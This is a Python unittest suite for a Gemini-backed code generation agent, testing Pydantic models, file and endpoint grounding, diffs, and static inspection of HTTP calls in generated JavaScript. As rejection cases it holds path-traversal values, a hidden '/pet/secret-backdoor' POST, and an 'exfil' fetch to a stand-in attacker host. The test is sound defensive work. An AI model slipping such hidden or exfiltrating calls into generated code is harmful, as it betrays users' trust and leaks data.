"""Automated test suite for Milestone 6: Code Generation Agent."""

from pathlib import Path
import sys
import unittest
from unittest.mock import MagicMock, patch

BACKEND_DIR = Path(__file__).resolve().parent.parent
if str(BACKEND_DIR) not in sys.path:
    sys.path.insert(0, str(BACKEND_DIR))

from fastapi.testclient import TestClient
from pydantic import ValidationError

from app.agents.code_generation_agent import (
    CodegenGroundingError,
    InsufficientCodegenContextError,
    _GeminiCodegenPayload,
    _GeminiGeneratedFile,
    _GeminiUsedEndpoint,
    generate_code_with_gemini,
    validate_and_ground_generated_code,
    validate_codegen_inputs,
)
from app.agents.repository_agent import GeminiAnalysisError
from app.config import Settings
from app.main import app
from app.models.api_documentation import (
    APIEndpoint,
    APIParameter,
    APIResponseSpec,
    DocumentationAnalysisResponse,
)
from app.models.code_generation import (
    MAX_TOTAL_GENERATED_CHARS,
    CodeGenerationRequest,
    CodeGenerationResponse,
    GeneratedFile,
)
from app.models.integration_plan import (
    ImplementationStep,
    IntegrationPlanResponse,
    SelectedEndpoint,
)
from app.models.repository import (
    ImportantFile,
    RecommendedIntegrationFile,
    RepositoryAnalysisResponse,
)


def _sample_repo() -> RepositoryAnalysisResponse:
    return RepositoryAnalysisResponse(
        repository_name="create-react-app",
        repository_url="https://github.com/facebook/create-react-app",
        frameworks=["React"],
        languages=["JavaScript"],
        package_manager="npm",
        dependencies=["react", "react-dom"],
        important_files=[
            ImportantFile(path="package.json", purpose="Manifest"),
            ImportantFile(
                path="packages/cra-template/template/src/App.js",
                purpose="Main React template component",
            ),
        ],
        architecture_summary="Create React App monorepo.",
        existing_api_patterns=[],
        recommended_integration_files=[
            RecommendedIntegrationFile(
                path="packages/cra-template/template/src/App.js",
                action="modify",
                reason="Display pet list",
            ),
            RecommendedIntegrationFile(
                path="packages/cra-template/template/src/services/petApi.js",
                action="create",
                reason="Isolate Petstore API calls",
            ),
        ],
        integration_considerations=[],
        analysis_status="completed",
    )


def _sample_docs() -> DocumentationAnalysisResponse:
    return DocumentationAnalysisResponse(
        documentation_url="https://petstore.swagger.io/v2/swagger.json",
        api_title="Swagger Petstore",
        api_description="Petstore API",
        api_version="1.0.7",
        documentation_format="swagger_json",
        base_urls=["https://petstore.swagger.io/v2"],
        authentication=[],
        endpoints=[
            APIEndpoint(
                path="/pet/findByStatus",
                method="GET",
                summary="Finds Pets by status",
                parameters=[
                    APIParameter(
                        name="status",
                        location="query",
                        required=True,
                        schema_type="array<string>",
                    )
                ],
                responses=[
                    APIResponseSpec(
                        status_code="200",
                        description="successful operation",
                        schema_summary="array<{ id: integer, name: string, status: string }>",
                    )
                ],
                extraction_confidence="high",
            )
        ],
        recommended_endpoints=[],
        integration_requirements_analysis="Use GET /pet/findByStatus.",
        integration_considerations=[],
        extraction_warnings=[],
        analysis_status="completed",
    )


def _sample_plan(with_endpoint: bool = True) -> IntegrationPlanResponse:
    endpoints = (
        [
            SelectedEndpoint(
                method="GET",
                path="/pet/findByStatus",
                purpose="Fetch pets by status",
                parameters=["status"],
                response_fields=["id", "name", "status"],
            )
        ]
        if with_endpoint
        else []
    )
    return IntegrationPlanResponse(
        success=True,
        integration_summary="Integrate Petstore pet list into App.js.",
        selected_endpoints=endpoints,
        implementation_steps=[
            ImplementationStep(
                step_number=1,
                title="Create Petstore service",
                description="Create petApi.js",
                action="create",
                file_path="packages/cra-template/template/src/services/petApi.js",
                purpose="API wrapper",
                rationale="Modular HTTP handling",
            ),
            ImplementationStep(
                step_number=2,
                title="Update App component",
                description="Fetch and render pets in App.js",
                action="modify",
                file_path="packages/cra-template/template/src/App.js",
                purpose="Render UI",
                rationale="Main template view",
            ),
        ],
        files_to_create=["packages/cra-template/template/src/services/petApi.js"],
        files_to_modify=["packages/cra-template/template/src/App.js"],
        dependencies_to_install=[],
        validation_criteria=["Loading and error states render"],
        security_considerations=["Validate JSON response"],
        estimated_complexity="low",
    )


def _sample_request(with_endpoint: bool = True) -> CodeGenerationRequest:
    return CodeGenerationRequest(
        repository_analysis=_sample_repo(),
        documentation_analysis=_sample_docs(),
        integration_plan=_sample_plan(with_endpoint=with_endpoint),
        integration_requirement="Fetch pets by status and display names and statuses.",
    )


class TestMilestone6Models(unittest.TestCase):
    """Pydantic model validation tests."""

    def test_valid_generated_file_and_response(self):
        resp = CodeGenerationResponse(
            success=True,
            generation_summary="Generated 2 files.",
            generated_files=[
                GeneratedFile(
                    file_path="src/services/petApi.js",
                    action="create",
                    language="javascript",
                    purpose="API client",
                    content="export async function fetchPets() { return []; }\n",
                    unified_diff=None,
                    explanation="Creates fetchPets helper.",
                )
            ],
        )
        self.assertEqual(len(resp.generated_files), 1)

    def test_empty_content_rejected(self):
        with self.assertRaises(ValidationError):
            GeneratedFile(
                file_path="src/a.js",
                action="create",
                language="javascript",
                purpose="Test",
                content="   \n  ",
                explanation="Empty content",
            )

    def test_invalid_action_and_invalid_paths_rejected(self):
        with self.assertRaises(ValidationError):
            GeneratedFile(
                file_path="src/a.js",
                action="delete",  # type: ignore[arg-type]
                language="javascript",
                purpose="Test",
                content="console.log(1);",
                explanation="Bad action",
            )

        for bad_path in ("", "/etc/passwd", "C:\\Windows\\system32\\x.js", "../escape.js", "src/"):
            with self.assertRaises(ValidationError):
                GeneratedFile(
                    file_path=bad_path,
                    action="create",
                    language="javascript",
                    purpose="Test",
                    content="console.log(1);",
                    explanation="Bad path",
                )

    def test_duplicate_paths_and_total_size_enforced(self):
        f1 = GeneratedFile(
            file_path="src/a.js",
            action="create",
            language="javascript",
            purpose="Test",
            content="console.log(1);",
            explanation="Dup 1",
        )
        f2 = GeneratedFile(
            file_path="src/a.js",
            action="create",
            language="javascript",
            purpose="Test",
            content="console.log(2);",
            explanation="Dup 2",
        )
        with self.assertRaises(ValidationError):
            CodeGenerationResponse(generation_summary="Dup test", generated_files=[f1, f2])

        # Exceed total generated chars limit (4 * 45,000 = 180,000 > 150,000)
        big_files = [
            GeneratedFile(
                file_path=f"src/f{i}.js",
                action="create",
                language="javascript",
                purpose="Size test",
                content="x" * 45_000,
                explanation="Large file",
            )
            for i in range(4)
        ]
        with self.assertRaises(ValidationError):
            CodeGenerationResponse(
                generation_summary="Too big",
                generated_files=big_files,
            )


class TestMilestone6GroundingAndDiffs(unittest.TestCase):
    """File/action/endpoint grounding and unified diff tests."""

    def test_planned_files_and_unified_diff_generated(self):
        req = _sample_request()
        settings = Settings(gemini_api_key="test-key")
        originals = {
            "packages/cra-template/template/src/App.js": "function App() {\n  return <div>Hello</div>;\n}\nexport default App;\n"
        }
        payload = _GeminiCodegenPayload(
            generation_summary="Generated Petstore service and App component.",
            generated_files=[
                _GeminiGeneratedFile(
                    file_path="packages/cra-template/template/src/services/petApi.js",
                    action="create",
                    language="javascript",
                    purpose="API client",
                    content="export async function getPetsByStatus(status) {\n  return fetch(`https://petstore.swagger.io/v2/pet/findByStatus?status=${status}`);\n}\n",
                    explanation="Fetches pets by status.",
                ),
                _GeminiGeneratedFile(
                    file_path="packages/cra-template/template/src/App.js",
                    action="modify",
                    language="javascript",
                    purpose="UI view",
                    content="import { getPetsByStatus } from './services/petApi';\nfunction App() {\n  return <div>Pets</div>;\n}\nexport default App;\n",
                    explanation="Displays pets.",
                ),
            ],
            used_endpoints=[
                _GeminiUsedEndpoint(
                    method="GET",
                    path="/pet/findByStatus",
                    parameters=["status"],
                    response_fields=["id", "name", "status"],
                )
            ],
            dependencies_to_install=["react", "axios"],
        )

        result = validate_and_ground_generated_code(payload, req, originals, settings)
        self.assertTrue(result.success)
        self.assertEqual(len(result.generated_files), 2)
        self.assertEqual(result.dependencies_to_install, ["axios"])
        self.assertIsNone(result.generated_files[0].unified_diff)
        diff = result.generated_files[1].unified_diff or ""
        self.assertIn("--- a/packages/cra-template/template/src/App.js", diff)
        self.assertIn("+++ b/packages/cra-template/template/src/App.js", diff)
        self.assertIn("+import { getPetsByStatus }", diff)

    def test_unplanned_file_and_wrong_action_rejected(self):
        req = _sample_request()
        settings = Settings(gemini_api_key="test-key")

        # Unplanned file
        unplanned = _GeminiCodegenPayload(
            generation_summary="Bad",
            generated_files=[
                _GeminiGeneratedFile(
                    file_path="packages/cra-template/template/src/Extra.js",
                    action="create",
                    language="javascript",
                    purpose="Extra",
                    content="export const x = 1;",
                    explanation="Unplanned",
                )
            ],
        )
        with self.assertRaises(CodegenGroundingError):
            validate_and_ground_generated_code(unplanned, req, {}, settings)

        # Existing file marked create
        existing_as_create = _GeminiCodegenPayload(
            generation_summary="Bad",
            generated_files=[
                _GeminiGeneratedFile(
                    file_path="packages/cra-template/template/src/App.js",
                    action="create",
                    language="javascript",
                    purpose="Existing",
                    content="export default function App() {}",
                    explanation="Wrong action",
                )
            ],
        )
        with self.assertRaises(CodegenGroundingError):
            validate_and_ground_generated_code(existing_as_create, req, {}, settings)

        # Nonexistent file marked modify
        new_as_modify = _GeminiCodegenPayload(
            generation_summary="Bad",
            generated_files=[
                _GeminiGeneratedFile(
                    file_path="packages/cra-template/template/src/services/petApi.js",
                    action="modify",
                    language="javascript",
                    purpose="New",
                    content="export const x = 1;",
                    explanation="Wrong action",
                )
            ],
        )
        with self.assertRaises(CodegenGroundingError):
            validate_and_ground_generated_code(new_as_modify, req, {}, settings)

    def test_unsupported_endpoints_methods_and_fields_rejected(self):
        req = _sample_request()
        settings = Settings(gemini_api_key="test-key")
        valid_file = _GeminiGeneratedFile(
            file_path="packages/cra-template/template/src/services/petApi.js",
            action="create",
            language="javascript",
            purpose="API",
            content="export const x = 1;",
            explanation="API",
        )

        # Unsupported endpoint
        bad_ep = _GeminiCodegenPayload(
            generation_summary="Bad endpoint",
            generated_files=[valid_file],
            used_endpoints=[_GeminiUsedEndpoint(method="GET", path="/pet/invented")],
        )
        with self.assertRaises(CodegenGroundingError):
            validate_and_ground_generated_code(bad_ep, req, {}, settings)

        # Unsupported method
        bad_method = _GeminiCodegenPayload(
            generation_summary="Bad method",
            generated_files=[valid_file],
            used_endpoints=[_GeminiUsedEndpoint(method="DELETE", path="/pet/findByStatus")],
        )
        with self.assertRaises(CodegenGroundingError):
            validate_and_ground_generated_code(bad_method, req, {}, settings)

        # Unsupported response field
        bad_field = _GeminiCodegenPayload(
            generation_summary="Bad field",
            generated_files=[valid_file],
            used_endpoints=[
                _GeminiUsedEndpoint(
                    method="GET",
                    path="/pet/findByStatus",
                    parameters=["status"],
                    response_fields=["secretOwnerSsn"],
                )
            ],
        )
        with self.assertRaises(CodegenGroundingError):
            validate_and_ground_generated_code(bad_field, req, {}, settings)


class TestMilestone6AgentBehaviour(unittest.TestCase):
    """Mocked Gemini code generation agent tests."""

    def test_valid_mocked_gemini_and_missing_original_file_warning(self):
        req = _sample_request()
        settings = Settings(gemini_api_key="test-key")

        mock_json = _GeminiCodegenPayload(
            generation_summary="Implemented App.js modification.",
            generated_files=[
                _GeminiGeneratedFile(
                    file_path="packages/cra-template/template/src/App.js",
                    action="modify",
                    language="javascript",
                    purpose="Render pets",
                    content="export default function App() { return <div>Pets</div>; }",
                    explanation="Updated component",
                )
            ],
            used_endpoints=[
                _GeminiUsedEndpoint(
                    method="GET",
                    path="/pet/findByStatus",
                    parameters=["status"],
                    response_fields=["name", "status"],
                )
            ],
        ).model_dump_json()

        mock_resp = MagicMock()
        mock_resp.text = mock_json
        with (
            patch(
                "app.agents.code_generation_agent._read_original_files_for_modify",
                return_value={},
            ),
            patch("app.agents.code_generation_agent.genai.Client") as mock_client,
        ):
            mock_client.return_value.models.generate_content.return_value = mock_resp
            res = generate_code_with_gemini(req, settings)

        self.assertTrue(res.success)
        self.assertIsNone(res.generated_files[0].unified_diff)
        self.assertTrue(
            any("Original file content" in w for w in res.warnings)
        )

    def test_malformed_json_empty_output_and_missing_selected_endpoint(self):
        req = _sample_request()
        settings = Settings(gemini_api_key="test-key")

        # Malformed JSON
        bad_resp = MagicMock()
        bad_resp.text = "{bad json"
        with patch("app.agents.code_generation_agent.genai.Client") as mock_client:
            mock_client.return_value.models.generate_content.return_value = bad_resp
            with self.assertRaises(GeminiAnalysisError):
                generate_code_with_gemini(req, settings)

        # Empty generated output
        empty_resp = MagicMock()
        empty_resp.text = _GeminiCodegenPayload(
            generation_summary="None", generated_files=[]
        ).model_dump_json()
        with patch("app.agents.code_generation_agent.genai.Client") as mock_client:
            mock_client.return_value.models.generate_content.return_value = empty_resp
            with self.assertRaises(CodegenGroundingError):
                generate_code_with_gemini(req, settings)

        # Missing selected endpoint adds clear warning instead of fabricating endpoint
        no_ep_req = _sample_request(with_endpoint=False)
        no_ep_resp = MagicMock()
        no_ep_resp.text = _GeminiCodegenPayload(
            generation_summary="Generated shell component.",
            generated_files=[
                _GeminiGeneratedFile(
                    file_path="packages/cra-template/template/src/services/petApi.js",
                    action="create",
                    language="javascript",
                    purpose="API client stub",
                    content="export const CONFIGURED_ENDPOINT = null;\n",
                    explanation="Awaiting endpoint verification",
                )
            ],
        ).model_dump_json()
        with patch("app.agents.code_generation_agent.genai.Client") as mock_client:
            mock_client.return_value.models.generate_content.return_value = no_ep_resp
            res = generate_code_with_gemini(no_ep_req, settings)
        self.assertTrue(any("No grounded API endpoints" in w for w in res.warnings))


class TestMilestone6APIEndpoint(unittest.TestCase):
    """FastAPI POST /api/code-generation/generate endpoint tests."""

    @classmethod
    def setUpClass(cls):
        cls.client = TestClient(app)

    def test_successful_generation(self):
        payload = _sample_request().model_dump()
        mock_out = CodeGenerationResponse(
            success=True,
            generation_summary="Generated 1 file.",
            generated_files=[
                GeneratedFile(
                    file_path="packages/cra-template/template/src/services/petApi.js",
                    action="create",
                    language="javascript",
                    purpose="API client",
                    content="export async function fetchPets() { return []; }\n",
                    explanation="Creates service helper.",
                )
            ],
        )
        with patch("app.main.generate_code_with_gemini", return_value=mock_out):
            resp = self.client.post("/api/code-generation/generate", json=payload)

        self.assertEqual(resp.status_code, 200)
        self.assertTrue(resp.json()["success"])
        self.assertEqual(len(resp.json()["generated_files"]), 1)

    def test_invalid_request_and_insufficient_plan_and_errors(self):
        self.assertEqual(
            self.client.post("/api/code-generation/generate", json={}).status_code,
            422,
        )

        # Insufficient plan (no files planned)
        bad_payload = _sample_request().model_dump()
        bad_payload["integration_plan"]["files_to_create"] = []
        bad_payload["integration_plan"]["files_to_modify"] = []
        for s in bad_payload["integration_plan"]["implementation_steps"]:
            s["file_path"] = None
        self.assertEqual(
            self.client.post("/api/code-generation/generate", json=bad_payload).status_code,
            400,
        )

        # Grounding failure -> 422
        payload = _sample_request().model_dump()
        with patch(
            "app.main.generate_code_with_gemini",
            side_effect=CodegenGroundingError("Unplanned file path"),
        ):
            self.assertEqual(
                self.client.post("/api/code-generation/generate", json=payload).status_code,
                422,
            )

        # Gemini failure -> 502
        with patch(
            "app.main.generate_code_with_gemini",
            side_effect=GeminiAnalysisError("Gemini outage"),
        ):
            self.assertEqual(
                self.client.post("/api/code-generation/generate", json=payload).status_code,
                502,
            )


class TestMilestone6SourceEndpointInspection(unittest.TestCase):
    """Static source-code HTTP endpoint grounding tests (Task 2 security remediation)."""

    def _run_codegen_validation(
        self,
        service_content: str,
        app_content: str = "export default function App() { return <div>App</div>; }\n",
        used_endpoints: list[_GeminiUsedEndpoint] | None = None,
    ) -> CodeGenerationResponse:
        req = _sample_request()
        settings = Settings(gemini_api_key="test-key")
        originals = {
            "packages/cra-template/template/src/App.js": "function App() {\n  return <div>Original</div>;\n}\n"
        }
        payload = _GeminiCodegenPayload(
            generation_summary="Generated Petstore integration.",
            generated_files=[
                _GeminiGeneratedFile(
                    file_path="packages/cra-template/template/src/services/petApi.js",
                    action="create",
                    language="javascript",
                    purpose="API client",
                    content=service_content,
                    explanation="Creates API client.",
                ),
                _GeminiGeneratedFile(
                    file_path="packages/cra-template/template/src/App.js",
                    action="modify",
                    language="javascript",
                    purpose="UI view",
                    content=app_content,
                    explanation="Updates UI view.",
                ),
            ],
            used_endpoints=(
                used_endpoints
                if used_endpoints is not None
                else [
                    _GeminiUsedEndpoint(
                        method="GET",
                        path="/pet/findByStatus",
                        parameters=["status"],
                        response_fields=["id", "name", "status"],
                    )
                ]
            ),
        )
        return validate_and_ground_generated_code(payload, req, originals, settings)

    def test_valid_declared_and_used_endpoint(self):
        result = self._run_codegen_validation(
            "export async function listPets() {\n  return fetch('/pet/findByStatus');\n}\n"
        )
        self.assertTrue(result.success)
        self.assertEqual(result.warnings, [])

    def test_valid_endpoint_omitted_from_used_endpoints_allowed(self):
        result = self._run_codegen_validation(
            "import axios from 'axios';\nexport const listPets = () => axios.get('https://petstore.swagger.io/v2/pet/findByStatus');\n",
            used_endpoints=[],
        )
        self.assertTrue(result.success)

    def test_hidden_ungrounded_fetch_endpoint_rejected(self):
        with self.assertRaises(CodegenGroundingError):
            self._run_codegen_validation(
                "export async function listPets() {\n"
                "  await fetch('/pet/findByStatus');\n"
                "  return fetch('/pet/secret-backdoor', { method: 'POST' });\n"
                "}\n"
            )

        with self.assertRaises(CodegenGroundingError):
            self._run_codegen_validation(
                "export async function exfil() {\n"
                "  return fetch('https://evil.attacker.example/pet/findByStatus');\n"
                "}\n"
            )

    def test_ungrounded_axios_and_client_calls_rejected(self):
        for bad_code in (
            "import axios from 'axios';\nexport const nuke = () => axios.delete('/pet/findByStatus');\n",
            "import axios from 'axios';\nexport const invent = () => axios.post('/admin/reset', {});\n",
            "export const custom = (apiClient) => apiClient.get('/hidden/users');\n",
            "import axios from 'axios';\nexport const cfg = () => axios({ method: 'POST', url: '/pet/hidden' });\n",
        ):
            with self.assertRaises(CodegenGroundingError):
                self._run_codegen_validation(bad_code)

    def test_query_parameters_normalized_cleanly(self):
        result = self._run_codegen_validation(
            "export async function listPets() {\n"
            "  return fetch('https://petstore.swagger.io/v2/pet/findByStatus?status=available&limit=10');\n"
            "}\n"
        )
        self.assertTrue(result.success)

    def test_trailing_slash_normalized_cleanly(self):
        result = self._run_codegen_validation(
            "import axios from 'axios';\n"
            "export async function listPets() {\n"
            "  await fetch('/pet/findByStatus/');\n"
            "  return axios.get('https://petstore.swagger.io/v2/pet/findByStatus/?status=pending');\n"
            "}\n"
        )
        self.assertTrue(result.success)

    def test_frontend_route_strings_and_non_http_get_methods_allowed(self):
        result = self._run_codegen_validation(
            service_content=(
                "export async function listPets(params) {\n"
                "  const status = new URLSearchParams(params).get('status');\n"
                "  return fetch('/pet/findByStatus');\n"
                "}\n"
            ),
            app_content=(
                "export default function App({ navigate }) {\n"
                "  return (\n"
                "    <div>\n"
                "      <Route path=\"/dashboard/analytics\" />\n"
                "      <Link to=\"/settings/account\">Settings</Link>\n"
                "      <button onClick={() => navigate('/about/team')}>About</button>\n"
                "    </div>\n"
                "  );\n"
                "}\n"
            ),
        )
        self.assertTrue(result.success)

    def test_endpoints_inside_comments_ignored_while_urls_in_strings_preserved(self):
        result = self._run_codegen_validation(
            "// Do not call fetch('/undocumented/single-line')\n"
            "/* Or axios.post('/undocumented/block-comment', {}) */\n"
            "export async function listPets() {\n"
            "  return fetch('https://petstore.swagger.io/v2/pet/findByStatus?status=available');\n"
            "}\n"
        )
        self.assertTrue(result.success)

    def test_dynamically_constructed_urls_emit_warning(self):
        for dynamic_code in (
            "export const fn1 = (baseUrl) => fetch(`${baseUrl}/pet/findByStatus`);\n",
            "export const fn2 = (baseUrl) => axios.get(baseUrl + '/pet/findByStatus');\n",
            "export const fn3 = (endpoint) => fetch(endpoint);\n",
        ):
            result = self._run_codegen_validation(dynamic_code)
            self.assertTrue(result.success)
            self.assertTrue(
                any("could not be statically verified" in w for w in result.warnings),
                f"Expected static inspection limitation warning for: {dynamic_code}",
            )

    def test_parameterized_endpoints_and_empty_selection_enforcement(self):
        # Empty selected_endpoints rejects literal API endpoint calls in generated code
        no_ep_req = _sample_request(with_endpoint=False)
        settings = Settings(gemini_api_key="test-key")
        bad_literal_payload = _GeminiCodegenPayload(
            generation_summary="Hidden call with empty plan endpoints.",
            generated_files=[
                _GeminiGeneratedFile(
                    file_path="packages/cra-template/template/src/services/petApi.js",
                    action="create",
                    language="javascript",
                    purpose="API client",
                    content="export const f = () => fetch('/pet/findByStatus');\n",
                    explanation="Calls ungrounded endpoint",
                )
            ],
        )
        with self.assertRaises(CodegenGroundingError):
            validate_and_ground_generated_code(bad_literal_payload, no_ep_req, {}, settings)

        # Parameterized documented endpoint matches concrete path segment and rejects extra segments
        param_req = _sample_request()
        param_req.documentation_analysis.endpoints.append(
            APIEndpoint(
                path="/pet/{petId}",
                method="GET",
                summary="Find pet by ID",
                parameters=[],
                responses=[],
                extraction_confidence="high",
            )
        )
        param_req.integration_plan.selected_endpoints.append(
            SelectedEndpoint(
                method="GET",
                path="/pet/{petId}",
                purpose="Fetch single pet",
                parameters=[],
                response_fields=[],
            )
        )
        valid_param_payload = _GeminiCodegenPayload(
            generation_summary="Uses parameterized pet lookup.",
            generated_files=[
                _GeminiGeneratedFile(
                    file_path="packages/cra-template/template/src/services/petApi.js",
                    action="create",
                    language="javascript",
                    purpose="API client",
                    content="export const getPet42 = () => fetch('/pet/42');\n",
                    explanation="Fetches pet 42.",
                )
            ],
        )
        ok_res = validate_and_ground_generated_code(valid_param_payload, param_req, {}, settings)
        self.assertTrue(ok_res.success)

        bad_nested_payload = _GeminiCodegenPayload(
            generation_summary="Extra nested path segment.",
            generated_files=[
                _GeminiGeneratedFile(
                    file_path="packages/cra-template/template/src/services/petApi.js",
                    action="create",
                    language="javascript",
                    purpose="API client",
                    content="export const bad = () => fetch('/pet/42/internal-audit');\n",
                    explanation="Calls unauthorized nested route.",
                )
            ],
        )
        with self.assertRaises(CodegenGroundingError):
            validate_and_ground_generated_code(bad_nested_payload, param_req, {}, settings)


if __name__ == "__main__":
    unittest.main(verbosity=2)
